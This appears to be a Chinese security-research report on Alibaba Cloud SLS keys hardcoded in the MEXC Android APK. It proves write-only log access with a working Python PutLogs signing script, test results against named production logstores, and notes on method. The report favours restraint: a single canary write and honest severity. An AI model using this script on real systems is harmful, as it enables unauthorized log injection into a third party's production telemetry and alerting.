# MEXC APK 硬编码阿里云 SLS AK —— PutLogs 写权限验证

## 结论
两对 APK 内嵌 AK/SK 的 `log:PutLogs` 均被 RAM Allow，可向 MEXC 生产 logstore
（`molor-app-logs-default` / `molor-app-performance-project`）写入任意 protobuf 日志条目；
同凭据的读取类 action 全部 ImplicitDeny（write-only）。影响上限 = 遥测/告警/看板投毒，
不含读取、删除、账号接管。

## 端点
```
POST https://<project>.<region>.log.aliyuncs.com/logstores/<logstore>/shards/lb
```

## 签名配方（SLS v0.6.0 LOG）
```
StringToSign = "POST\n"
             + md5(body).hexdigest().upper() + "\n"
             + Content-Type + "\n"
             + Date + "\n"
             + CanonicalizedLOGHeaders
             + "/logstores/<logstore>/shards/lb"

CanonicalizedLOGHeaders = 仅 x-log-* 头，key 小写，按 key 升序，每项 "k:v\n"
Authorization = "LOG <AK>:<base64(hmac-sha1(SK, StringToSign))>"
```
GET 用同一套：`"GET\n" + "" + "\n" + "" + "\n" + Date + "\n" + canon + "/logstores/<logstore>/index"`。

## 脚本
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""阿里云 SLS PutLogs canary 写入探针（只写 1 条即停）。
   AK/SK 从官方 APK classes5.dex（md.c / md.c$a）静态提取。

   判据：
     200 + x-log-requestid            -> PutLogs 被 Allow（写权限成立）
     401 Unauthorized/ImplicitDeny    -> 签名有效，但该 action 无权
     401 InvalidAccessKeyId           -> 凭据失效/已轮换
     401 SignatureNotMatch            -> 本地签名构造错误（代理改头/Date 过期）
     404 LogStoreNotExist             -> 存在性检查先于鉴权，不能当授权探针
"""
import argparse
import base64
import hashlib
import hmac
import time
import uuid
from email.utils import formatdate

import requests


# ---------- 最小 protobuf 编码（LogGroup / Log / Log.Content） ----------
def _varint(n):
    out = b""
    while True:
        b = n & 0x7F
        n >>= 7
        out += bytes([b | (0x80 if n else 0)])
        if not n:
            return out


def _tag(field, wt):
    return _varint((field << 3) | wt)


def _pb_bytes(field, data):
    if isinstance(data, str):
        data = data.encode()
    return _tag(field, 2) + _varint(len(data)) + data


def _pb_u32(field, value):
    return _tag(field, 0) + _varint(int(value))


def build_loggroup(topic, source, contents):
    """contents: dict[str, str] -> 单条 Log 的 LogGroup 序列化体"""
    log = _pb_u32(1, int(time.time()))          # Log.Time
    for k, v in contents.items():
        content = _pb_bytes(1, k) + _pb_bytes(2, v)   # Content{Key,Value}
        log += _pb_bytes(2, content)                  # Log.Contents
    lg = _pb_bytes(1, log)                      # LogGroup.Logs
    lg += _pb_bytes(3, topic)                   # LogGroup.Topic
    lg += _pb_bytes(4, source)                  # LogGroup.Source
    return lg


# ---------- 签名 ----------
def canon_log_headers(headers):
    items = sorted((k.lower(), v) for k, v in headers.items()
                   if k.lower().startswith("x-log-"))
    return "".join("%s:%s\n" % (k, v) for k, v in items)


def _sign(sk, sts):
    return base64.b64encode(
        hmac.new(sk.encode(), sts.encode(), hashlib.sha1).digest()
    ).decode()


def put_logs(ak, sk, project, logstore, region, topic, contents, source="artex-probe"):
    body = build_loggroup(topic, source, contents)
    md5 = hashlib.md5(body).hexdigest().upper()
    date = formatdate(usegmt=True)
    h = {
        "x-log-apiversion": "0.6.0",
        "x-log-bodyrawsize": str(len(body)),
        "x-log-signaturemethod": "hmac-sha1",
        "Content-Type": "application/x-protobuf",
        "Content-MD5": md5,
        "Date": date,
    }
    resource = "/logstores/%s/shards/lb" % logstore
    sts = "POST\n%s\n%s\n%s\n%s%s" % (md5, h["Content-Type"], date,
                                      canon_log_headers(h), resource)
    h["Authorization"] = "LOG %s:%s" % (ak, _sign(sk, sts))
    url = "https://%s.%s.log.aliyuncs.com%s" % (project, region, resource)
    s = requests.Session()
    s.trust_env = False          # 不走系统代理（代理会改写 Date/头 -> SignatureNotMatch）
    r = s.post(url, headers=h, data=body, timeout=20)
    return url, h, r


def get_index(ak, sk, project, logstore, region):
    """读权限对照：期望 401 Unauthorized(log:GetIndex) 而非 SignatureNotMatch"""
    date = formatdate(usegmt=True)
    resource = "/logstores/%s/index" % logstore
    h = {"Date": date}
    sts = "GET\n\n\n%s\n%s" % (date, resource)
    h["Authorization"] = "LOG %s:%s" % (ak, _sign(sk, sts))
    url = "https://%s.%s.log.aliyuncs.com%s" % (project, region, resource)
    s = requests.Session()
    s.trust_env = False
    return url, h, s.get(url, headers=h, timeout=20)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--ak", required=True)
    ap.add_argument("--sk", required=True)
    ap.add_argument("--project", required=True,
                    help="molor-app-logs-default | molor-app-performance-project")
    ap.add_argument("--logstore", required=True,
                    help="molor-app-logs-default-logstore | molor-app-performance-logstore")
    ap.add_argument("--region", default="ap-southeast-1")
    ap.add_argument("--marker", default="")
    ap.add_argument("--read-control", action="store_true",
                    help="同时跑 GET /index 读权限对照")
    args = ap.parse_args()

    marker = args.marker or ("artex-canary-" + uuid.uuid4().hex[:16])
    topic = "artex-probe-" + uuid.uuid4().hex[:16]

    url, h, r = put_logs(args.ak, args.sk, args.project, args.logstore,
                         args.region, topic, {"artex_probe_marker": marker})
    print("URL        :", url)
    print("marker     :", marker, " topic:", topic)
    print("HTTP       :", r.status_code)
    print("request-id :", r.headers.get("x-log-requestid"))
    print("Body       :", r.text[:800])

    if r.status_code == 200:
        print("\n[+] PutLogs 被 Allow，canary 已被该 logstore 接收（写权限成立）")
    elif "InvalidAccessKeyId" in r.text:
        print("\n[-] 凭据已失效/轮换")
    elif "ImplicitDeny" in r.text:
        print("\n[~] 签名有效但该 action 无权（读/写边界需分别结论）")
    elif "SignatureNotMatch" in r.text:
        print("\n[!] 本地签名构造错误：检查 Date 时效、是否被代理改头、资源串")
    elif "LogStoreNotExist" in r.text:
        print("\n[?] logstore 不存在（存在性检查先于鉴权，不能当授权结论）")

    if args.read_control:
        u2, h2, r2 = get_index(args.ak, args.sk, args.project, args.logstore, args.region)
        print("\n[读对照] GET", u2, "->", r2.status_code, r2.text[:400])
        print("  期望 401 Unauthorized + log:GetIndex ImplicitDeny => write-only")


if __name__ == "__main__":
    main()
```

## 实测记录（一次即可定案）
| 用例 | 目标 | 结果 |
|---|---|---|
| PutLogs（AK1） | molor-app-logs-default-logstore | HTTP/2 200，x-log-requestid 6AFE513417335D855D2B1D40 |
| PutLogs（AK2） | molor-app-performance-logstore | HTTP/2 200，x-log-requestid 6AFE5151F352350DCE51E855 |
| 阴性对照（伪 AK） | 同路径 | 401 AccessKeyId not found: LTAI5tFAKEinvalid000000 |
| 读对照 GetIndex | 同 logstore | 401 log:GetIndex ImplicitDeny |
| 读对照 GetLogStoreLogs | 同 logstore | 401 log:GetLogStoreLogs ImplicitDeny |

## 方法学坑
- **logstore 存在性先于鉴权**：伪造 AK + 不存在的 logstore 也返回 404 `LogStoreNotExist`，
  因此不能拿 404/200 的存在性差异去推断授权，必须看 200 与 `x-log-requestid`。
- **不要批量写**：这是生产业务日志库，只写 1 条唯一 marker、立即停手并记录 requestid 作为证据；
  若需清理只能由资产方在 SLS 控制台按 topic/marker 删除。
- **写权限 ≠ 高价值**：无读取/删除/账号接管，按"日志注入（完整性/可用性噪声）"定 medium，
  报告里要如实写明上限，不要包装成数据泄露。